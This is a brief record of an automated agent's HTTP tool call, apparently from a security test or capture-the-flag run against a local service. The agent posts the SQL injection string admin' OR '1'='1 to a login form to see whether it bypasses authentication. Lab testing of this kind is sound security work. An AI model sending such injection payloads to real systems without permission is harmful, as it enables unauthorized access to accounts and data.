# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, observe if SQL injection bypasses auth returning 302 to /profile","directly_call_identifier":"sqli_login_test","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"username=admin' OR '1'='1\u0026password=anything","redirect-times":"0","show-request":"yes","timeout":"10","url":"http://127.0.0.1:32807/login"}}
```

